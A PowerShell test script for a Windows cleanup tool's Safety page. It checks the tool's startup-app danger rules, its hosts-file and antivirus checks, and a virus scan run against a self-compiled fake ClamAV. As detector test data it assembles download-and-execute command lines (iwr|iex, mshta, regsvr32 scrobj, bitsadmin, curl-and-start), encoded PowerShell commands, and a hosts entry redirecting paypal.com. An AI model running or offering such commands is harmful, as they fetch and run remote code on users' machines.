# The page Safety: the safety check with made-up startup apps, and the virus scan with a pretend scanner. Run prepare.ps1 first.
# No real virus and no whole virus-like command is in here: such commands are put together while the test runs, and nothing runs them.
$t0 = Get-Date; . "$PSScriptRoot\common.ps1"
function Test-That([string]$n, $ok) { "$(if ($ok) { 'pass' } else { 'FAIL' })  $n" }
function Wait-Until($what, [int]$seconds = 60) { for ($i = 0; $i -lt $seconds * 4; $i++) { if (& $what) { return $true }; Start-Sleep -Milliseconds 250 }; $false }
function Find-Text([string]$pattern) { foreach ($e in $root.FindAll($TS::Descendants, (New-Object Windows.Automation.PropertyCondition ($A::ControlTypeProperty, [Windows.Automation.ControlType]::Text)))) { if ($e.Current.Name -match $pattern) { return $e.Current.Name } } }
function Test-Checked { if (Find-Id 'SafetyWork') { return $false }; Start-Sleep -Milliseconds 700; -not (Find-Id 'SafetyWork') } # all five looks are done
function Scroll-More([double]$to) { $s = (Find-Id 'More').GetCurrentPattern([Windows.Automation.ScrollPattern]::Pattern); if ($s.Current.VerticallyScrollable) { $s.SetScrollPercent(-1, $to); Start-Sleep -Milliseconds 400 } }

"--- the rules, without a window"
$b = [Reflection.Assembly]::LoadFrom("$PSScriptRoot\dark\Broom.exe"); $safe = $b.GetType('Safe'); $virus = $b.GetType('Virus')
$ps = 'power' + 'shell.exe'; $web = 'ht' + 'tps://example.invalid/a'; $get = 'c' + 'url'; $temp = [IO.Path]::GetTempPath(); $long = 'QUJD' * 12
$loads = 'It downloads something and runs it'; $hides = 'It hides what it runs'; $place = 'It runs from a folder where nothing should start from'
foreach ($x in @(
    @("$ps -w 1 -c `"$('i' + 'wr') $web | $('i' + 'ex')`"", $loads), @("$ps -c `"(New-Object $('Net.Web' + 'Client')).$('Down' + 'loadString')('$web') | $('Invoke-' + 'Expression')`"", $loads), @("cmd /c $get -o %TEMP%\a.dat $web & start %TEMP%\a.dat", $loads),
    @("$('ms' + 'hta') $web", $loads), @("$('regsvr' + '32') /s /i:$web scrobj.dll", $loads), @("cmd.exe /c $('bits' + 'admin') /transfer a $web C:\a\b.exe && C:\a\b.exe", $loads),
    @("$ps -NoP $('-en' + 'c') $long", $hides), @("$ps $('-e' + ' ')$long", $hides), @("$ps -c `"[Convert]::$('FromBase' + '64String')('$long')`"", $hides),
    @("`"$($temp)a b\x.exe`" /quiet", $place), @("C:\Users\Public\x.exe", $place), @("%TEMP%\x.exe", $place), @("wscript.exe `"$($b.GetType('Personal').GetMethod('DownloadFolder').Invoke($null, @()))\x.vbs`"", $place), @("`"$env:SystemRoot\Temp\x.exe`"", $place),
    @('"C:\Program Files\Example\app.exe" --minimized', ''), @("$ps -ExecutionPolicy Bypass -WindowStyle Hidden -File C:\Tools\backup.ps1", ''), @("cmd /c $get $web/ping > C:\Tools\ping.txt", ''), @('"C:\Users\a\AppData\Local\Discord\Update.exe" --processStart Discord.exe', ''),
    @('C:\Windows\system32\cmd.exe /q /c del /q "C:\Users\a\AppData\Local\Microsoft\OneDrive\Update\OneDriveSetup.exe"', ''), @('rundll32.exe C:\Windows\System32\example.dll,Start', ''), @('"C:\Tempest\game.exe"', ''), @('', ''))) {
    $said = $safe.GetMethod('Danger').Invoke($null, @($x[0])); Test-That "$(if ($x[1]) { 'dangerous' } else { 'fine' }): $($x[0].Substring(0, [Math]::Min(24, $x[0].Length)))... $said" ($said -eq $x[1]) }
function Get-Sent([string]$t) { $n = $safe.GetMethod('Sent').Invoke($null, @($t)); "$($n -join ','); $($safe.GetMethod('Serious').Invoke($null, @(,$n)) -join ',')" }
Test-That 'hosts: only this device' ((Get-Sent "# a comment`r`n127.0.0.1 localhost`r`n10.0.0.1 $env:COMPUTERNAME $env:COMPUTERNAME.example.net # me") -eq '; ')
Test-That 'hosts: an ad blocker is fine' ((Get-Sent "0.0.0.0 ads.example.com`n0.0.0.0 ads.google.com") -eq 'ads.example.com,ads.google.com; ')
Test-That 'hosts: a bank page and Windows Update are not' ((Get-Sent "1.2.3.4`twww.paypal.com update.microsoft.com`n1.2.3.4 notpaypal.com") -eq 'www.paypal.com,update.microsoft.com,notpaypal.com; www.paypal.com,update.microsoft.com')
function Get-Antivirus($all) { $l = New-Object 'Collections.Generic.List[Collections.Generic.KeyValuePair[string,int]]'; foreach ($a in $all) { $l.Add([Collections.Generic.KeyValuePair[string,int]]::new($a[0], $a[1])) }; $r = $safe.GetMethod('Antivirus').Invoke($null, [object[]](,$l.PSObject.BaseObject)); if ($r) { "$($r.Level) $($r.Title), $($r.Note)" } }
Test-That "Defender on: $(Get-Antivirus @(,@('Defender', 397568)))" ((Get-Antivirus @(,@('Defender', 397568))) -match '^0 .*Defender watches')
Test-That "another one on, Defender off: $(Get-Antivirus @(@('Defender', 393472), @('Other', 266240)))" ((Get-Antivirus @(@('Defender', 393472), @('Other', 266240))) -match '^0 .*, Other watches')
Test-That "old list: $(Get-Antivirus @(,@('Defender', 397584)))" ((Get-Antivirus @(,@('Defender', 397584))) -match '^1 The virus list is old')
Test-That "all off: $(Get-Antivirus @(,@('Defender', 393472)))" ((Get-Antivirus @(,@('Defender', 393472))) -match '^2 No virus protection'); Test-That 'nothing known: no guess' ($null -eq (Get-Antivirus @()))
$line = $virus.GetMethod('Read').Invoke($null, @('C:\a: b\c (1).zip: Made.Up-1 FOUND')); Test-That 'a line of ClamAV' ($line.Key -eq 'C:\a: b\c (1).zip' -and $line.Value -eq 'Made.Up-1 FOUND')

# The pretend scanner calls every file with "looks bad" in its name a virus. "mode.txt" next to it says how it behaves.
$clam = "$PSScriptRoot\build\clam"; Remove-Item $clam -Recurse -Force -ErrorAction Ignore; New-Item -ItemType Directory -Force $clam | Out-Null
$code = 'using System; using System.IO; using System.Linq; using System.Text; using System.Threading; class P { static int Main(string[] a) { Console.OutputEncoding = new UTF8Encoding(false); string at = AppDomain.CurrentDomain.BaseDirectory, m = File.Exists(at + "mode.txt") ? File.ReadAllText(at + "mode.txt").Trim() : ""; BODY } }'
Add-Type -TypeDefinition $code.Replace('BODY', 'if (m == "offline") return 1; File.WriteAllText("main.cvd", ""); File.AppendAllText(at + "lists.txt", "x"); return 0;') -OutputAssembly "$clam\freshclam.exe" -OutputType ConsoleApplication
Add-Type -TypeDefinition $code.Replace('class P', 'class Q').Replace('BODY', 'if (m == "crash") return -1073741819; bool bad = false; foreach (string f in File.ReadAllLines(a.First(x => x.StartsWith("--file-list=")).Substring(12))) { if (m == "slow") Thread.Sleep(700); bool b = f.Contains("looks bad"); bad |= b; Console.WriteLine(f + ": " + (b ? "Made.Up.Virus-1 FOUND" : "OK")); File.AppendAllText(at + "seen " + a.First(x => x.StartsWith("--file-list=")).Replace("--file-list=", ""), f + "\n"); } return bad ? 1 : 0;') -OutputAssembly "$clam\clamscan.exe" -OutputType ConsoleApplication

# Projects in Git stay whole: no copies, screenshots or empty folders from there, also when ".git" is a file, as in a worktree
$g = "$PSScriptRoot\git test"; Remove-Item $g -Recurse -Force -ErrorAction Ignore; foreach ($d in '.git', 'own\code\.git', 'own\code\docs', 'own\code\none', 'own\tree\docs', 'own\plain', 'own\bare') { New-Item -ItemType Directory -Force "$g\$d" | Out-Null }
[IO.File]::WriteAllText("$g\own\tree\.git", 'gitdir: x'); $bytes = New-Object byte[] 20000; foreach ($d in 'code\docs', 'tree\docs', 'plain') { foreach ($n in 'x.pdf', 'y.pdf', 'Screenshot 1.png') { [IO.File]::WriteAllBytes("$g\own\$d\$n", $bytes) } }
Get-ChildItem $g -Recurse -Directory | ForEach-Object { $_.CreationTime = $_.LastWriteTime = (Get-Date).AddDays(-30) }
$roots = [Collections.Generic.List[string]]::new(); $roots.Add("$g\own"); $none = [Action[double]] { }; $mine = $b.GetType('Personal')
$l = @($mine.GetMethod('Copies').Invoke($null, @($roots.PSObject.BaseObject, "$g\none", $none))); Test-That "copies only outside Git projects: $($l.Path -join ', ')" ($l.Count -ge 2 -and -not ($l | Where-Object { $_.Path -notlike "$g\own\plain\*" }))
$l = @($mine.GetMethod('Hollows').Invoke($null, @($roots.PSObject.BaseObject, $none))); Test-That "empty folders only outside Git projects: $($l.Path -join ', ')" ($l.Count -eq 1 -and $l[0].Path -eq "$g\own\bare")
# A project without Git, like SAMPLE: listed last in its set, marked, and no button ticks it. A loose script in Downloads itself marks nothing
$g2 = "$g\own2"; New-Item -ItemType Directory -Force "$g2\SAMPLE\branding", "$g2\photos" | Out-Null; foreach ($f in 'SAMPLE\start.ps1', 'loose.py') { [IO.File]::WriteAllText("$g2\$f", 'x') }
foreach ($f in 'SAMPLE\branding\logo.png', 'photos\logo.png', 'photos\logo two.png') { [IO.File]::WriteAllBytes("$g2\$f", $bytes) }; $roots = [Collections.Generic.List[string]]::new(); $roots.Add($g2)
$l = $mine.GetMethod('Copies').Invoke($null, @($roots.PSObject.BaseObject, "$g\none", $none)); $l = @($mine.GetMethod('Mark').Invoke($null, @($l.PSObject.BaseObject, $roots.PSObject.BaseObject)))
Test-That "a project without Git comes last, with a warning: $($l.Path -join ', ')" ($l.Count -eq 3 -and $l[2].Needed -and $l[2].Path -like '*SAMPLE*' -and $l[2].Note -like 'Part of a project*' -and -not $l[0].Needed -and -not $l[1].Needed)
Remove-Item $g -Recurse -Force
foreach ($look in 'dark', 'light') {
    "--- $look"; $dir = "$PSScriptRoot\$look"; $made = "$dir\test-files"
    Remove-Item "$dir\clam", "$dir\data\Virus list", "$dir\starts.txt", "$made\hosts" -Recurse -Force -ErrorAction Ignore; [IO.File]::WriteAllText("$dir\data\prefs.txt", "agreed=yes`nadmin=each")
    foreach ($f in 'Downloads\looks bad (1).exe', "Documents\caf$([char]0xE9)\looks bad.zip", 'Documents\project\package.json', 'Documents\project\node_modules\looks bad 2.js', 'Documents\project\build\looks bad 3.exe', 'Documents\build\fine.exe', 'Documents\letter.docx', 'Desktop\empty.exe') { New-Item -ItemType Directory -Force (Split-Path "$made\$f") | Out-Null; [IO.File]::WriteAllText("$made\$f", $(if ($f -match 'empty') { '' } else { 'made up' })) }
    try {
        Open-Copy; Start-Sleep -Milliseconds 2000; Test-That 'Home has both tiles' ((Find-Name 'Safety check') -and (Find-Name 'Virus scan'))
        Use-Tab 'TabSafety'; Test-That "title: $(Read-Id 'HeadTitle')" ((Read-Id 'HeadTitle') -eq 'Safety'); Test-That 'the status: not checked yet' ((Find-Name 'Not checked yet') -and (Find-Name 'Next: start the safety check. It only looks')); Test-That 'without ClamAV it offers to get it' (Find-Name 'Get ClamAV'); Save-View 's-empty'
        Push-Button (Find-Name 'Get ClamAV'); Test-That "it asks first: $(Read-Id 'SheetTitle')" ((Read-Id 'SheetTitle') -eq 'Get ClamAV?'); Save-View 's-get'; Push-Button (Find-Id 'SheetNo')

        "real settings of this device"
        Push-Button (Find-Name 'Start the safety check'); Test-That "it asks first: $(Read-Id 'SheetTitle')" ((Read-Id 'SheetTitle') -eq 'Start a safety check?'); Push-Button (Find-Id 'SheetYes')
        Test-That "check: $(if (Wait-Until { (Read-Id 'Status') -match 'worry|look' -and (Test-Checked) } 240) { Read-Id 'Status' })" ((Read-Id 'Status') -match 'worry|look')
        Save-View 's-cards'; Show-All; foreach ($part in "Windows' protection", 'What starts by itself', 'Internet settings') { Test-That "part: $part" (Find-Name $part) }
        $root.FindAll($TS::Descendants, (New-Object Windows.Automation.PropertyCondition ($A::ControlTypeProperty, [Windows.Automation.ControlType]::Text))) | ForEach-Object { $_.Current.Name } | Where-Object { $_.Length -gt 3 } | ForEach-Object { "      $_" }
        Save-View 's-real'; Scroll-More 100; Save-View 's-real2'; Scroll-More 0

        "made-up startup apps and hosts"
        [IO.File]::WriteAllLines("$dir\starts.txt", @("Loader`t$ps -c `"$('i' + 'wr') $web | $('i' + 'ex')`"", "Gone app`t`"C:\Nowhere\gone.exe`"`tC:\Nowhere\gone.exe", "Good app`t`"$env:SystemRoot\explorer.exe`"`t$env:SystemRoot\explorer.exe")); [IO.File]::WriteAllText("$made\hosts", "1.2.3.4 www.paypal.com`n")
        Push-Button (Find-Name 'Start the safety check'); Push-Button (Find-Id 'SheetYes'); [void](Wait-Until { (Find-Name 'Loader') -and (Test-Checked) } 240); Show-All
        Test-That "Loader: $(Find-Text '^It downloads something')" (Find-Text '^It downloads something and runs it'); Test-That "the status on top: $(Find-Text '^\d+ things? needs? a look$')" (Find-Text '^\d+ things? needs? a look$'); Test-That 'it leads to Startup' (Find-Name 'Startup apps: Loader')
        Test-That "Gone app: $(Find-Text '^Its program is gone')" (Find-Text '^Its program is gone'); Test-That 'the good app is not listed' (-not (Find-Name 'Good app'))
        Test-That 'hosts: red' (Find-Name 'Well-known websites are sent somewhere else'); Save-View 's-made'; Scroll-More 60; Save-View 's-made2'
        Push-Button (Find-Name 'Startup apps: Loader'); Test-That 'the button opens Startup' (Test-Tab 'TabStart'); $n = Find-Id 'SheetNo'; if ($n -and -not $n.Current.IsOffscreen) { Push-Button $n }; Use-Tab 'TabSafety'

        "virus scan"
        Copy-Item $clam "$dir\clam" -Recurse; Use-Tab 'TabHome'; Use-Tab 'TabSafety'; Scroll-More 0
        function Start-Scan([string]$mode) { [IO.File]::WriteAllText("$dir\clam\mode.txt", $mode); Push-Button (Find-Name 'Scan for viruses'); Push-Button (Find-Id 'SheetYes') }
        Start-Scan 'offline'; [void](Wait-Until { (Read-Id 'Status') -match "didn't arrive" }); Test-That "no internet, no list: $(Read-Id 'Status')" ((Read-Id 'Status') -match "virus list didn't arrive")
        Start-Scan 'crash'; [void](Wait-Until { (Read-Id 'Status') -match "couldn't scan" } 120); Test-That "a crash is never clean: $(Read-Id 'Status')" ((Read-Id 'Status') -match "couldn't scan")
        Start-Scan 'slow'; Test-That 'it shows a percentage' (Wait-Until { Find-Text '^Scanning for viruses… [1-9]' } 120); Save-View 's-scan'
        Push-Button (Find-Name 'Stop: Scanning for viruses…'); [void](Wait-Until { (Read-Id 'Status') -match '^Stopped' } 20); Test-That "stop: $(Read-Id 'Status')" ((Read-Id 'Status') -match '^Stopped'); Start-Sleep -Milliseconds 500; Test-That 'no scanner is left' (-not (Get-Process clamscan -ErrorAction Ignore))
        Remove-Item "$dir\clam\seen*"; Start-Scan ''; [void](Wait-Until { (Read-Id 'Status') -match 'dangerous' } 120); Test-That "found: $(Read-Id 'Status')" ((Read-Id 'Status') -match '^2 files look dangerous'); Test-That 'it says a scanner can be wrong' (Find-Text '^A scanner can be wrong'); Save-View 's-found'
        $seen = Get-Content "$dir\clam\seen*" -Encoding UTF8 | Where-Object { $_ -like "$made*" } | ForEach-Object { $_.Substring($made.Length + 1) }; "  own files it looked at: $($seen -join ' | ')"
        Test-That 'tool folders, letters and empty files are left out' (-not ($seen -match 'node_modules|project\\build|docx|empty')); Test-That 'an ordinary folder "build" is not' ($seen -contains 'Documents\build\fine.exe')
        Test-That 'the list came once, not for each scan' ((Get-Item "$dir\clam\lists.txt").Length -eq 1); Test-That 'no list of files is left behind' (-not (Test-Path "$dir\data\Virus list\files*.txt"))
        Push-Button (Find-Name 'Move looks bad (1).exe to the Recycle Bin'); Test-That "it asks first: $(Read-Id 'SheetTitle')" ((Read-Id 'SheetTitle') -match '^Move looks bad'); Save-View 's-move'
        if ($env:CI) { Push-Button (Find-Id 'SheetYes'); [void](Wait-Until { -not (Test-Path "$made\Downloads\looks bad (1).exe") } 20); Start-Sleep -Milliseconds 800; Test-That 'moved, and gone from the list' (-not (Test-Path "$made\Downloads\looks bad (1).exe") -and -not (Find-Name 'looks bad (1).exe') -and (Find-Name 'looks bad.zip')) } else { Push-Button (Find-Id 'SheetNo') } # only GitHub's machines get something in the real bin
        Test-That "last scan: $(Find-Text '\d{4}, \d+ files?, 2 found')" (Find-Text '\d{4}, \d+ files?, 2 found')
        Start-Scan 'offline'; [void](Wait-Until { (Read-Id 'Status') -match '^1 file looks|^2 files' } 60); Test-That "no internet later, the old list still works: $(Read-Id 'Status')" ((Read-Id 'Status') -match 'dangerous')
        Start-Scan 'slow'; [void](Wait-Until { Find-Text '^Scanning for viruses… [1-9]' } 120); [void]$p.CloseMainWindow(); [void]$p.WaitForExit(8000); if (-not $p.HasExited) { $y = Find-Id 'SheetYes'; if ($y) { Push-Button $y }; [void]$p.WaitForExit(8000) }; Start-Sleep -Milliseconds 700; Test-That 'closing Broom ends the scanner' ($p.HasExited -and -not (Get-Process clamscan -ErrorAction Ignore))
    } finally { if ($p -and -not $p.HasExited) { $p.Kill() }; Start-Sleep -Milliseconds 300; Remove-Item "$dir\clam", "$dir\data\Virus list", "$dir\starts.txt", "$made\hosts", "$made\Desktop", "$made\Documents\project", "$made\Documents\build", "$made\Documents\caf*", "$made\Documents\letter.docx", "$made\Downloads\looks bad*" -Recurse -Force -ErrorAction Ignore }
}
"took $([int]((Get-Date) - $t0).TotalSeconds) s"
